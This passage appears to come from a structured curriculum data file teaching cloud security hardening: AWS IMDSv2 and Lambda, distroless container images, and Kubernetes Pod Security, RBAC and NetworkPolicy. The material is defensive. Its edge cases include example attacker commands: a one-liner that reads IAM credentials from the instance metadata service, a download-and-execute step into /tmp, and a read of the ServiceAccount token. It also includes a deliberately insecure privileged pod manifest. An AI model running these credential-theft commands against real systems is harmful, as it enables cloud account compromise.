resource "aws_lambda_function_url" "webhook" {
  function_name      = aws_lambda_function.processor.function_name
  authorization_type = "AWS_IAM" # Require SigV4 authenticated callers
}

resource "aws_lambda_permission" "allow_orders_bucket" {
  statement_id   = "AllowScopedS3Invoke"
  action         = "lambda:InvokeFunction"
  function_name  = aws_lambda_function.processor.function_name
  principal      = "s3.amazonaws.com"
  source_account = data.aws_caller_identity.current.account_id
  source_arn     = aws_s3_bucket.orders_inbound.arn
}

resource "aws_lambda_function" "processor" {
  function_name = "order-processor"
  role          = aws_iam_role.lambda_exec.arn
  layers        = ["arn:aws:lambda:us-east-1:177933569100:layer:AWS-Parameters-and-Secrets-Lambda-Extension:12"]
  environment {
    variables = {
      DB_SECRET_ARN = aws_secretsmanager_secret.db_creds.arn # Reference ARN only, never raw secret
    }
  }
}`,
        annotation:
          "Mandates IMDSv2 with `hop_limit = 1`, requires `AWS_IAM` SigV4 auth on the Function URL, pins S3 invoke permissions with `source_account` and `source_arn` against confused-deputy triggers, and fetches secrets dynamically via the Secrets Lambda Extension (`localhost:2773` with `X-Aws-Parameters-Secrets-Token`).",
      },
      walkthrough: [
        "Set `http_tokens = \"required\"` and `http_put_response_hop_limit = 1` across all EC2 Launch Templates, enable account defaults (`aws ec2 modify-instance-metadata-defaults --http-tokens required --http-put-response-hop-limit 1`), and lock them via SCP (Stage 5 #73).",
        "Adopt EKS Pod Identity or IRSA for container workloads so pods receive scoped OIDC/projected tokens instead of touching host EC2 metadata.",
        "Lock down Lambda Function URLs with `AWS_IAM` or API Gateway authorizers, bind event triggers with `source_arn` and `source_account`, and validate event payloads against strict schemas.",
        "Move Lambda credentials out of plaintext environment variables into Secrets Manager fetched at runtime via local extension caching (granting the execution role scoped `secretsmanager:GetSecretValue` and `kms:Decrypt`).",
      ],
    },
    caveats: [
      {
        title: "Legacy SDKs and Third-Party Agents Silently Fail on IMDSv2",
        detail:
          "Older AWS SDKs, Docker metadata probes, or monitoring agents may only support IMDSv1; track `MetadataNoToken` CloudWatch metrics before flipping `http_tokens` to `required` in production.",
        example:
          "Flipping `http_tokens = \"required\"` on a legacy fleet running `boto3 1.9` breaks credential refresh on boot until the `MetadataNoToken` CloudWatch metric drops to `0` after SDK upgrades.",
      },
      {
        title: "Lambda /tmp Directory and Global Variables Persist Across Warm Starts",
        detail:
          "Downloading customer files or decrypted tokens into `/tmp` or module-level globals without cleanup risks cross-invocation data leakage if tenant isolation fails.",
        example:
          "Tenant A's invocation writes `/tmp/invoice.pdf` and fails to unlink it; Tenant B's warm-start invocation 3 seconds later reads the leftover `/tmp/invoice.pdf`.",
      },
      {
        title: "Containers Using hostNetwork Bypass hop_limit = 1",
        detail:
          "Setting `http_put_response_hop_limit = 1` only drops the `PUT` response across an L3 bridge/NAT hop; containers running with `hostNetwork: true` or Docker `--network host` share the host network namespace and still receive `TTL=1` responses directly, so pair `hop_limit = 1` with Restricted Pod Security Standards.",
        example:
          "A daemon pod with `spec.hostNetwork: true` runs `curl -X PUT -H \"X-aws-ec2-metadata-token-ttl-seconds: 60\" http://169.254.169.254/latest/api/token` and succeeds despite `http_put_response_hop_limit = 1`.",
      },
    ],
    edgeCases: [
      {
        title: "IMDSv2 Bypassed by Local RCE or ECS 169.254.170.2 Task Endpoint",
        scenario:
          "Teams assume IMDSv2 prevents all metadata credential theft, but an attacker with local RCE simply runs `curl -X PUT` to grab a token, or an SSRF bug hits the ECS task credentials endpoint at `169.254.170.2` (which uses `GET` with `$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`, not IMDSv2 `PUT`).",
        mitigation:
          "Apply strict least privilege to every EC2/ECS/Lambda IAM role, enforce `hop_limit = 1`, and pair IMDSv2 with SSRF egress blocking on `169.254.0.0/16`.",
        example:
          "A local RCE shell simply runs `T=$(curl -sX PUT -H \"X-aws-ec2-metadata-token-ttl-seconds: 60\" http://169.254.169.254/latest/api/token); curl -H \"X-aws-ec2-metadata-token: $T\" http://169.254.169.254/latest/meta-data/iam/security-credentials/app-role`.",
      },
      {
        title: "HTTP Proxy Forwarding PUT Method and Custom Headers",
        scenario:
          "An SSRF vulnerability inside a misconfigured reverse proxy or headless browser allows the attacker to specify arbitrary HTTP methods (`PUT`) and headers (`X-aws-ec2-metadata-token-ttl-seconds`), defeating IMDSv2 method/header checks.",
        mitigation:
          "Block link-local `169.254.0.0/16` at the application URL validator (resolve-then-validate, Stage 1 #14) and host firewall.",
        example:
          "An SSRF in a server-side webhook tester that accepts user-chosen `method: \"PUT\"` and `headers: {\"X-aws-ec2-metadata-token-ttl-seconds\": \"21600\"}` fetches the IMDSv2 token directly unless `169.254.0.0/16` is blocked.",
      },
      {
        title: "Lambda Confused Deputy via Missing SourceAccount Condition",
        scenario:
          "A Lambda resource policy grants `s3.amazonaws.com` permission to invoke the function without `aws:SourceAccount` or `aws:SourceArn`, allowing another AWS account's bucket to trigger processing.",
        mitigation:
          "Always bind Lambda invoke resource policies to exact `aws:SourceArn` and `aws:SourceAccount` conditions.",
        example:
          "`aws lambda add-permission --principal s3.amazonaws.com --action lambda:InvokeFunction` without `--source-account` allows an external account's S3 bucket event to invoke your order-processing Lambda.",
      },
    ],
    detection: [
      {
        source: "Amazon CloudWatch Metrics (AWS/EC2 MetadataNoToken & MetadataNoTokenRejected)",
        signal:
          "Non-zero `MetadataNoToken` confirms active unauthenticated IMDSv1 `GET` requests (legacy SDK or GET-SSRF probing); spikes in `MetadataNoTokenRejected` on IMDSv2-required instances flag active blocked IMDSv1 enumeration.",
        example:
          "CloudWatch alarm triggers when `AWS/EC2 MetadataNoTokenRejected` jumps from `0` to `47` in 5 minutes on `i-0f81c2`, flagging an active IMDSv1 SSRF scan against a hardened instance.",
      },
      {
        source: "Amazon GuardDuty & AWS CloudTrail (EC2 / STS Telemetry)",
        signal:
          "GuardDuty `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS` or `.InsideAWS` when temporary EC2/ECS/Lambda role credentials are used outside their originating host/account, plus CloudTrail `ec2:ModifyInstanceMetadataOptions` lowering `HttpTokens` to `optional` or raising `HttpPutResponseHopLimit`.",
        example:
          "GuardDuty fires `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS` for `ASIA...` credentials issued to `i-0f81c2` and replayed from `198.51.100.42`.",
      },
      {
        source: "AWS Config Managed Rules & CloudTrail Lambda Control-Plane Logs",
        signal:
          "`ec2-imdsv2-check` or `lambda-function-public-access-prohibited` reporting `NON_COMPLIANT`, or CloudTrail `lambda:CreateFunctionUrlConfig`/`UpdateFunctionUrlConfig` with `AuthType: NONE` and `lambda:AddPermission` granting `Principal: \"*\"` without `SourceAccount`.",
        example:
          "CloudTrail logs `eventName: \"CreateFunctionUrlConfig\"` with `requestParameters.authType: \"NONE\"` alongside AWS Config `lambda-function-public-access-prohibited: NON_COMPLIANT`.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Launch a sandbox EC2 instance with IMDSv1 enabled, demonstrate credential theft via a local `GET`-only SSRF test proxy, then enforce `http_tokens = \"required\"` and `hop_limit = 1` and verify both `GET`-SSRF failure and container-bridge isolation alongside Lambda config audits.",
      tools: ["AWS CLI", "Terraform", "Checkov", "Pacu (authorized sandbox lab)"],
      verificationSteps: [
        "With `http_tokens = \"optional\"` on a sandbox EC2 instance, run `curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/` (or through a local GET-only SSRF proxy) and confirm temporary credentials return HTTP `200`.",
        "Switch the instance to `http_tokens = \"required\"` and `hop_limit = 1`, re-run `curl -i http://169.254.169.254/latest/meta-data/` without a token, and verify HTTP `401 Unauthorized` (and from a bridged Docker container on the host, confirm the `PUT` token request times out).",
        "Confirm `aws ec2 describe-instances` reports `HttpTokens: \"required\"` and `HttpPutResponseHopLimit: 1` across all running instances.",
        "Inspect Lambda configurations via `aws lambda get-function-configuration` and `aws lambda get-function-url-config` to confirm zero plaintext secrets in `Environment.Variables`, zero public `NONE` Function URLs, and scoped `SourceAccount`/`SourceArn` on trigger policies.",
      ],
    },
    relatedIds: [13, 14, 71, 73],
  },
  {
    id: 75,
    slug: "75-container-image-hardening",
    stageId: 5,
    title: "Container Image Hardening",
    type: "Defensive",
    difficulty: "Intermediate",
    summary:
      "Shrink the container attack surface. Build minimal or distroless images with no shells or package managers. Run as a non-root UID (user identifier), mount a read-only root filesystem, drop all capabilities, and pin images by immutable sha256 digest.",
    mentalModel:
      "A container image carries the software supply chain and the runtime toolkit an attacker gets after RCE (remote code execution). A full Debian or Alpine userland gives attackers curl, tar, shells, and hundreds of unrelated CVEs. Running as UID 0 with default capabilities lets one process flaw change network or filesystem state. Distroless multi-stage builds, immutable sha256 digests, read-only filesystems, and non-root runtimes remove the attack tools and stop tag tampering.",
    instantExamples: {
      small:
        "Switching `FROM golang:1.25` to a multi-stage `FROM gcr.io/distroless/static-debian12:nonroot@sha256:...` with `USER 65532:65532` and `--read-only --cap-drop=ALL` removes `/bin/sh`, `curl`, `gcc`, and root privileges in one build.",
      tricky:
        "Writing `USER nonroot` in a Dockerfile breaks Kubernetes pods with `runAsNonRoot: true` (`CreateContainerConfigError`) because kubelet cannot resolve username strings without a numeric UID like `USER 65532:65532`.",
    },
    standards: [
      "CIS Docker Benchmark",
      "NIST SP 800-190 (Container Image Security)",
      "OWASP Docker Security Cheat Sheet",
      "OWASP Top 10:2025 A03 (Software Supply Chain Failures)",
    ],
    subtopics: [
      {
        title: "Multi-Stage Builds & Distroless / Scratch Images",
        explanation:
          "Compile code and install build dependencies in a builder stage, then copy only the compiled binary or minimal runtime assets into a distroless or scratch base image containing zero shells (/bin/sh), package managers, or curl/wget.",
        keyMechanism:
          "Removing interactive shells and package managers shrinks image CVE counts by 80-95% and prevents trivial curl | sh post-exploitation.",
        example:
          "Copying only `/out/api` into `distroless/static-debian12:nonroot` drops image size from `840 MB` (with `bash`, `apt`, and 110 OS CVEs) to `14 MB` where `execve(\"/bin/sh\")` fails with `ENOENT`.",
      },
      {
        title: "Non-Root UID Execution & Stripped Setuid Binaries",
        explanation:
          "Configure explicit high non-root UIDs/GIDs (such as 65532:65532) via USER instructions so an application exploit never starts with UID 0. Strip any residual setuid/setgid file bits during image assembly.",
        keyMechanism:
          "Non-root UIDs restrict filesystem writes inside the container and limit impact if a volume mount maps host paths.",
        example:
          "Running `COPY --chown=0:0 --chmod=0555 /out/api /api` and `USER 65532:65532` guarantees the app process cannot overwrite `/api` or escalate via setuid helpers even if a mounted path is writable.",
      },
      {
        title: "Read-Only RootFS & Dropping All Capabilities",
        explanation:
          "Run containers with readOnlyRootFilesystem: true, cap_drop: [ALL], and allowPrivilegeEscalation: false (no-new-privileges) so attackers cannot modify application binaries, drop webshells on disk, or abuse default Linux capabilities like CAP_NET_RAW.",
        keyMechanism:
          "Kernel overlayfs is mounted MS_RDONLY and PR_SET_NO_NEW_PRIVS blocks setuid/file-capability transitions.",
        example:
          "Starting a container with `--read-only --cap-drop=ALL --security-opt=no-new-privileges:true` makes an RCE write to `/app/backdoor.so` fail with `EROFS` and blocks raw-socket ARP/packet sniffing (`CAP_NET_RAW`).",
      },
      {
        title: "Immutable Digest Pinning vs. Mutable Tags",
        explanation:
          "Container tags (including version tags like :22-alpine or :latest) are mutable pointers that can be overwritten by compromised registries or upstream rebuilds. Pin FROM lines and deployment manifests by cryptographic sha256 digest.",
        keyMechanism:
          "Content-addressable image@sha256:... references guarantee bit-for-bit reproducible pulls verified against OCI manifest digests.",
        example:
          "Pinning `FROM gcr.io/distroless/static-debian12@sha256:6b2a...` instead of `:nonroot` ensures a compromised upstream mirror re-pushing the `:nonroot` tag fails digest verification on `docker pull`.",
      },
    ],
    practicalExample: {
      title: "Migrating from Mutable Root Builder Image to Digest-Pinned Distroless",
      scenario:
        "A Go API service is built inside a single-stage Debian-based `golang:1.25` image running as root with `gcc`, `curl`, `bash`, and `apt` left intact in production.",
      vulnerableOrAttack: {
        language: "dockerfile",
        filename: "Dockerfile.insecure",
        code: `FROM golang:1.25
WORKDIR /app
COPY . .
RUN go build -o /usr/local/bin/api ./cmd/api
# Ships full Go toolchain, apt, curl, bash, and runs as UID 0 (root)!
EXPOSE 8080
CMD ["/usr/local/bin/api"]`,
        annotation:
          "Uses a mutable tag, ships compilers/shells/curl into production, and executes as UID 0, turning any RCE into immediate full-toolchain exploitation.",
      },
      hardenedOrDefense: {
        language: "dockerfile",
        filename: "Dockerfile.hardened",
        code: `# syntax=docker/dockerfile:1
# Example sha256 digests; resolve real digests with \`crane digest\`
FROM golang:1.25.5-bookworm@sha256:4b8f8c7a9d3f2e1c0a7b6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f1a0b9c8d7e6f5a AS builder
WORKDIR /src
COPY go.mod go.sum ./
RUN go mod download
COPY . .
RUN CGO_ENABLED=0 GOOS=linux go build -trimpath -ldflags="-s -w" -o /out/api ./cmd/api

FROM gcr.io/distroless/static-debian12:nonroot@sha256:6b2a3c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f9a0b1c2d3e4f5a6b7c8d9e0f1a2b
COPY --from=builder --chown=0:0 --chmod=0555 /out/api /api
USER 65532:65532
EXPOSE 8080
ENTRYPOINT ["/api"]`,
        annotation:
          "Pins both builder and distroless runtime images by immutable `sha256` digest, compiles a static binary, omits shells/package tools, owns `/api` as `0:0` mode `0555` so the non-root process cannot modify its own binary, and runs as numeric UID `65532:65532`.",
      },
      walkthrough: [
        "Split the Dockerfile into a build stage and a minimal `distroless/static-debian12:nonroot` runtime stage, marking copied binaries root-owned read/execute-only (`--chown=0:0 --chmod=0555`).",
        "Pin every `FROM` base image by full `@sha256:...` digest (resolved with `crane digest`) and automate digest bumps via Renovate or Dependabot.",
        "Run the container runtime with `--read-only --cap-drop=ALL --security-opt=no-new-privileges:true`.",
        "Verify the built image contains zero high/critical OS CVEs using Trivy and sign the digest with Sigstore Cosign (Stage 6 #89).",
      ],
    },
    caveats: [
      {
        title: "Distroless Breaks Standard kubectl exec Debugging Workflows",
        detail:
          "Because distroless ships no shell or `ps`/`curl`, engineers cannot exec into crashed pods; adopt `kubectl debug` with ephemeral debug containers instead of re-adding `bash` to production images.",
        example:
          "`kubectl exec -it deploy/api -- /bin/sh` fails with `executable file not found in $PATH`; engineers instead run `kubectl debug -it pod/api --image=busybox --target=api` to inspect live processes.",
      },
      {
        title: "Scratch Images Lack CA Certificates and Timezone Data",
        detail:
          "Moving all the way to `FROM scratch` drops `/etc/ssl/certs/ca-certificates.crt` and `/etc/passwd`, breaking outbound TLS calls unless copied explicitly from the builder stage (`distroless/static` includes CA certs and a nonroot user).",
        example:
          "A Go service moved to `FROM scratch` crashes on its first HTTPS API call with `x509: certificate signed by unknown authority` because `/etc/ssl/certs/ca-certificates.crt` was not copied from the builder.",
      },
      {
        title: "Dynamic-Linking (glibc/CGO) Mismatches Crash distroless/static at Startup",
        detail:
          "`gcr.io/distroless/static-debian12` omits `libc.so.6`, so Go/Rust binaries built with `CGO_ENABLED=1` or native shared libraries fail immediately with `exec /api: no such file or directory`; keep `CGO_ENABLED=0` for static builds or switch to `distroless/cc-debian12` when glibc is required.",
        example:
          "Building without `CGO_ENABLED=0` dynamically links `/lib64/ld-linux-x86-64.so.2`, causing `distroless/static-debian12` to crash on startup with the misleading error `exec /api: no such file or directory`.",
      },
    ],
    edgeCases: [
      {
        title: "Distroless Image Pinning by Mutable Tag vs. sha256 Digest",
        scenario:
          "A team switches to `gcr.io/distroless/static-debian12:nonroot` but leaves off the `@sha256:...` digest; an upstream supply-chain compromise or registry mirror rewrite can silently serve malicious layers under the same tag.",
        mitigation:
          "Always pin both Dockerfile `FROM` lines and Kubernetes container specs by immutable `@sha256:...` digest, enforced via admission control (Stage 5 #77).",
        example:
          "A Deployment specifying `image: ghcr.io/corp/api:v1.4.2` silently pulls a trojanized layer when an attacker with registry push rights overwrites the `v1.4.2` tag with a new manifest digest.",
      },
      {
        title: "Writable Mounted tmpfs/emptyDir Volumes Allowing Dropped Payloads",
        scenario:
          "Enabling `readOnlyRootFilesystem: true` protects `/app` and `/usr`, yet an application writing scratch files to a mounted `/tmp` `emptyDir` lets an attacker write and execute an ELF binary there.",
        mitigation:
          "Mount writable scratch directories with `noexec,nosuid,nodev` where supported, or block execution from writable paths via AppArmor/Tetragon LSM.",
        example:
          "Even with `readOnlyRootFilesystem: true`, an RCE writes an ELF binary to a mounted `/tmp` `emptyDir` (`curl -o /tmp/x && chmod +x /tmp/x && /tmp/x`) unless `/tmp` is mounted `noexec` or blocked by LSM.",
      },
      {
        title: "Dockerfile USER Non-Root Overridden at Runtime or Non-Numeric Username",
        scenario:
          "Running `docker run -u 0` or deploying to Kubernetes without `runAsNonRoot: true` silently overrides the Dockerfile `USER` directive, while a string `USER nonroot` causes kubelet `runAsNonRoot: true` to reject the pod with `CreateContainerConfigError` because kubelet cannot resolve non-numeric names.",
        mitigation:
          "Set numeric `USER 65532:65532` in the Dockerfile and enforce `runAsNonRoot: true` and `allowPrivilegeEscalation: false` at the Kubernetes PodSecurity/admission layer.",
        example:
          "An image built with `USER nonroot` fails kubelet admission under `runAsNonRoot: true` with `container has runAsNonRoot and image has non-numeric user (nonroot)`, while `docker run -u 0` silently restores UID `0`.",
      },
    ],
    detection: [
      {
        source: "CI/CD Image & Dockerfile Scanners (Trivy / Grype / Hadolint)",
        signal:
          "Pipeline failures on unpinned `FROM` tags (`DL3006`), `USER root` (`DL3002`), residual setuid/setgid binaries (`find / -perm /6000`), or High/Critical fixable OS vulnerabilities in the final runtime stage.",
        example:
          "Hadolint fails CI with `Dockerfile:1 DL3006 warning: Always tag the version of an image explicitly` and `DL3002 warning: Last USER should not be root`, while Trivy reports `Total: 42 (HIGH: 29, CRITICAL: 13)` on `golang:1.25` vs `0` on distroless.",
      },
      {
        source: "Container Registry Continuous Vulnerability & Attestation Monitoring",
        signal:
          "Daily re-scans of deployed `@sha256:` digests alerting when a previously clean pinned image accumulates a newly disclosed CISA KEV CVE or lacks a valid Sigstore Cosign signature.",
        example:
          "Nightly registry scan alerts `Image ghcr.io/corp/api@sha256:6b2a... matched new CISA KEV CVE-2026-XXXX` or `cosign verify failed: no matching signatures`.",
      },
      {
        source: "Runtime Container Audit & eBPF Telemetry (Falco / Tetragon / CRI)",
        signal:
          "Containers starting with `uid=0`, `CAP_NET_RAW`/`CAP_SYS_ADMIN`, writable root filesystems (`overlayfs` writes to `/usr`, `/bin`, or `/api`), or any `/bin/sh` execution inside workloads expected to run distroless.",
        example:
          "Falco logs `Warning Unexpected shell in distroless workload (user=root container=api proc=/bin/sh image=ghcr.io/corp/api:latest)` when an unhardened image slips into production.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Build both the single-stage root Go Dockerfile and the digest-pinned distroless multi-stage Dockerfile locally, compare attacker-toolchain exposure and Trivy CVE counts, and run the hardened image with `--read-only`, `--cap-drop=ALL`, and `--security-opt=no-new-privileges:true`.",
      tools: ["Trivy", "Docker / BuildKit", "Dive", "Crane"],
      verificationSteps: [
        "Run `docker run --rm --entrypoint /bin/sh <insecure-image> -c \"id && which curl gcc\"` to prove the unhardened image executes as `uid=0(root)` with compilers and downloaders present.",
        "Run `trivy image` on both images and confirm a sharp drop in OS packages and CVEs on the distroless image.",
        "Confirm `docker run --rm --entrypoint /bin/sh <hardened-image>` fails because no shell exists, and running with `--read-only --cap-drop=ALL --security-opt=no-new-privileges:true` serves traffic cleanly.",
        "Run `docker inspect` to verify `Config.User` is numeric `65532:65532`, binary permissions are `0555` owned by `0:0` (via `dive`), and `RepoDigests` matches the pinned `sha256`.",
      ],
    },
    relatedIds: [76, 77, 85, 89],
  },
  {
    id: 76,
    slug: "76-kubernetes-cluster-control-plane-hardening",
    stageId: 5,
    title: "Kubernetes Cluster & Control-Plane Hardening",
    type: "Defensive",
    difficulty: "Advanced",
    summary:
      "Lock down Kubernetes clusters. Enforce the Restricted Pod Security Standards, least-privilege RBAC (Role-Based Access Control) per namespace with no auto-mounted tokens, default-deny NetworkPolicies, etcd encryption through a KMS (Key Management Service), and kube-bench CIS checks.",
    mentalModel:
      "Kubernetes defaults favor developer speed. Pods auto-mount ServiceAccount API tokens. Flat pod networking lets any pod probe control-plane or database ports. Permissive manifests can mount hostPath or run privileged. Hardening sets four rings of control: pod to node with the Restricted PSS (Pod Security Standards), pod to API server with least-privilege RBAC and token opt-out, pod to pod with default-deny NetworkPolicy, and control-plane data with etcd encryption plus mTLS.",
    instantExamples: {
      small:
        "Labeling a namespace `pod-security.kubernetes.io/enforce: restricted` causes `kubectl apply` of a `privileged: true` or `hostPath: /` pod to fail immediately with `violates PodSecurity \"restricted:latest\"`.",
      tricky:
        "Deploying `NetworkPolicy` YAML on a cluster running basic Flannel silently accepts the object with zero errors while leaving every pod-to-pod port completely open.",
    },
    standards: [
      "CIS Kubernetes Benchmark",
      "Kubernetes Pod Security Standards (Restricted)",
      "NSA/CISA Kubernetes Hardening Guide",
      "MITRE ATT&CK Containers Matrix",
    ],
    subtopics: [
      {
        title: "Restricted Pod Security Standards (PSS) & Admission",
        explanation:
          "Enforce the built-in Pod Security Admission (PSA) Restricted profile via namespace labels to block privileged containers, hostPath, hostNetwork, hostPID/IPC, privilege escalation, and root execution before pods schedule.",
        keyMechanism:
          "Built-in API server admission checks pod-security.kubernetes.io/enforce=restricted without requiring external webhooks.",
        example:
          "With `pod-security.kubernetes.io/enforce: restricted`, a pod missing `allowPrivilegeEscalation: false`, `capabilities.drop: [\"ALL\"]`, or `seccompProfile.type: RuntimeDefault` is rejected synchronously by kube-apiserver.",
      },
      {
        title: "Least-Privilege RBAC & ServiceAccount Token Opt-Out",
        explanation:
          "Avoid cluster-admin or wildcard verb/resource bindings. Bind roles per namespace to exact verbs (get/list) and resource names, and set automountServiceAccountToken: false by default so compromised pods have no API credential.",
        keyMechanism:
          "RBAC SubjectAccessReview evaluates explicit Role/RoleBinding rules; opting out omits the projected ServiceAccount JWT volume entirely.",
        example:
          "Setting `automountServiceAccountToken: false` on the `default` ServiceAccount removes `/var/run/secrets/kubernetes.io/serviceaccount/token`, so a path-traversal bug cannot read a cluster JWT.",
      },
      {
        title: "Default-Deny NetworkPolicies & Control-Plane Isolation",
        explanation:
          "Deploy default-deny ingress and egress NetworkPolicies per namespace on a policy-aware CNI (Cilium or Calico), explicitly permitting only required DNS (UDP/TCP 53) and service-to-service ports while blocking access to node metadata IPs.",
        keyMechanism:
          "CNI eBPF/iptables rules enforce pod selector and CIDR policies at the veth/socket layer.",
        example:
          "A `default-deny-all` `NetworkPolicy` with `podSelector: {}` blocks a compromised web pod from curling `http://169.254.169.254` or scanning `payments-db:5432` while an explicit rule permits CoreDNS on port `53`.",
      },
      {
        title: "etcd KMS Encryption, Control-Plane mTLS & kube-bench",
        explanation:
          "Restrict etcd to mutual TLS communication from the API server only, encrypt Kubernetes Secrets at rest using KMS v2 envelope encryption, disable anonymous API server auth, and continuously audit control-plane flags with kube-bench.",
        keyMechanism:
          "API server EncryptionConfiguration wraps Secret DEKs with an external KMS KEK before persisting protobuf blobs into etcd.",
        example:
          "With `kms` v2 configured in `--encryption-provider-config`, reading `/registry/secrets/payments/db-creds` directly from `etcdctl get` returns `k8s:enc:kms:v2:...` ciphertext instead of base64 plaintext.",
      },
    ],
    practicalExample: {
      title: "Hardening a Kubernetes Deployment and Namespace Network Perimeter",
      scenario:
        "A workload namespace runs pods as privileged root with hostPath access to the node socket, inherits auto-mounted API tokens, and permits unrestricted east-west traffic across the cluster.",
      vulnerableOrAttack: {
        language: "yaml",
        filename: "insecure-k8s-workload.yaml",
        code: `apiVersion: apps/v1
kind: Deployment
metadata:
  name: legacy-worker
  namespace: payments
spec:
  selector:
    matchLabels:
      app: legacy-worker
  template:
    metadata:
      labels:
        app: legacy-worker
    spec:
      hostPID: true
      # automountServiceAccountToken defaults to true!
      containers:
        - name: worker
          image: corp/worker:latest
          securityContext:
            privileged: true # Grants full host device/kernel access
          volumeMounts:
            - name: host-root
              mountPath: /host
      volumes:
        - name: host-root
          hostPath:
            path: /`,
        annotation:
          "Privileged mode + `hostPID` + `hostPath: /` grants trivial root escape to the underlying node, while auto-mounted tokens enable Kubernetes API probing.",
      },
      hardenedOrDefense: {
        language: "yaml",
        filename: "hardened-k8s-workload.yaml",
        code: `apiVersion: v1
kind: Namespace
metadata:
  name: payments
  labels:
    pod-security.kubernetes.io/enforce: restricted
    pod-security.kubernetes.io/audit: restricted
    pod-security.kubernetes.io/warn: restricted
---
apiVersion: v1
kind: ServiceAccount
metadata:
  name: worker-sa
  namespace: payments
automountServiceAccountToken: false
---
apiVersion: apps/v1
kind: Deployment
metadata:
  name: payments-worker
  namespace: payments
spec:
  selector:
    matchLabels:
      app: payments-worker
  template:
    metadata:
      labels:
        app: payments-worker
    spec:
      serviceAccountName: worker-sa
      automountServiceAccountToken: false
      securityContext:
        runAsNonRoot: true
        runAsUser: 65532
        seccompProfile:
          type: RuntimeDefault
      containers:
        - name: worker
          image: ghcr.io/corp/worker@sha256:6b2a3c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f9a0b1c2d3e4f5a6b7c8d9e0f1a2b
          securityContext:
            allowPrivilegeEscalation: false
            readOnlyRootFilesystem: true
            capabilities:
              drop: ["ALL"]
---
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: default-deny-all
  namespace: payments
spec:
  podSelector: {}
  policyTypes: ["Ingress", "Egress"]
---
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: allow-coredns-egress
  namespace: payments
spec:
  podSelector: {}
  policyTypes: ["Egress"]
  egress:
    - to:
        - namespaceSelector:
            matchLabels:
              kubernetes.io/metadata.name: kube-system
          podSelector:
            matchLabels:
              k8s-app: kube-dns
      ports:
        - protocol: UDP
          port: 53
        - protocol: TCP
          port: 53`,
        annotation:
          "Enforces Restricted Pod Security Admission (enforce/audit/warn), disables ServiceAccount token mounting, drops all capabilities with `RuntimeDefault` seccomp, and pairs default-deny networking with a scoped CoreDNS egress allow rule.",
      },
      walkthrough: [
        "Label every application namespace with `pod-security.kubernetes.io/enforce: restricted`, `audit: restricted`, and `warn: restricted` to block privileged, `hostPath`, and root pods.",
        "Set `automountServiceAccountToken: false` on default and non-API ServiceAccounts so no JWT is projected into `/var/run/secrets`.",
        "Apply default-deny Ingress and Egress `NetworkPolicy` objects first, then pair explicit allow rules for CoreDNS (`kube-system` UDP/TCP 53) and required upstream services.",
        "Run `kube-bench` on control-plane and worker nodes to verify API server `--anonymous-auth=false`, etcd peer mTLS, and KMS v2 secret encryption.",
      ],
    },
    caveats: [
      {
        title: "Pod Security Admission Ignores Existing Running Pods Until Restart",
        detail:
          "Applying the `enforce=restricted` label blocks new non-compliant pods immediately, but already-running privileged pods remain alive until drained or recreated.",
        example:
          "Labeling `payments` with `enforce=restricted` prints warnings for existing pods but leaves an already-running `privileged: true` `legacy-worker` alive until manually evicted or rolled.",
      },
      {
        title: "Default-Deny Egress Without a DNS Rule Breaks All Service Discovery",
        detail:
          "Applying an empty Egress `NetworkPolicy` drops UDP/TCP port 53 to `kube-dns`/CoreDNS, causing immediate application timeouts unless an explicit `kube-system` DNS allow rule is paired.",
        example:
          "Applying `policyTypes: [\"Egress\"]` with no `egress:` block causes every pod in `payments` to fail with `lookup postgres.payments.svc.cluster.local: i/o timeout` because UDP/TCP `53` to `kube-dns` is dropped.",
      },
      {
        title: "Enabling KMS v2 Encryption Does Not Re-Encrypt Existing etcd Secrets",
        detail:
          "Updating kube-apiserver `--encryption-provider-config` to KMS v2 only encrypts newly created or modified Secrets; existing Secrets remain in their previous encoding in etcd until operators rewrite them with `kubectl get secrets --all-namespaces -o json | kubectl replace -f -`.",
        example:
          "After restarting kube-apiserver with KMS v2 enabled, `etcdctl get /registry/secrets/payments/old-key` still shows base64 plaintext until `kubectl get secrets -A -o json | kubectl replace -f -` rewrites it.",
      },
    ],
    edgeCases: [
      {
        title: "K8s automountServiceAccountToken Default Exposing API Credentials",
        scenario:
          "By default, Kubernetes mounts a ServiceAccount token into every pod even when the app never calls the Kubernetes API; a path traversal or SSRF/RCE lets attackers steal that JWT and enumerate cluster secrets or permissions.",
        mitigation:
          "Disable `automountServiceAccountToken: false` on the default ServiceAccount in every namespace and enforce it via admission control for non-controller pods.",
        example:
          "A stateless frontend pod with a file-read bug reads `/var/run/secrets/kubernetes.io/serviceaccount/token` and queries `GET https://kubernetes.default.svc/api/v1/namespaces/payments/secrets`.",
      },
      {
        title: "NetworkPolicy Manifests Silently Ignored by Non-Enforcing CNIs",
        scenario:
          "Teams deploy `NetworkPolicy` YAML objects onto a cluster running basic Flannel or AWS VPC CNI without network policy enforcement enabled, creating false confidence while all east-west ports stay wide open.",
        mitigation:
          "Verify CNI policy enforcement (Cilium, Calico, or AWS VPC CNI Network Policy mode) by running automated cross-pod `curl` failure checks in CI.",
        example:
          "`kubectl get netpol -n payments` lists `default-deny-all`, yet `kubectl exec web -- curl -m 2 http://admin-api.internal:8080` still returns `200 OK` because the cluster CNI lacks policy enforcement.",
      },
      {
        title: "etcd Secret Encryption Using Local Static AES Keys",
        scenario:
          "Configuring `EncryptionConfiguration` with a static `secretbox`/`aescbc` key stored on the control-plane filesystem protects raw etcd snapshots off-host, but anyone compromising control-plane disk access reads the key alongside etcd.",
        mitigation:
          "Use KMS v2 envelope encryption backed by cloud KMS or an external HSM so key material never resides statically on control-plane disks.",
        example:
          "An attacker who escapes to a control-plane node reads `/etc/kubernetes/enc/encryption-config.yaml` and `/var/lib/etcd/member/snap/db` from the same disk, decrypting every Secret offline.",
      },
    ],
    detection: [
      {
        source: "Kubernetes API Server Audit Logs",
        signal:
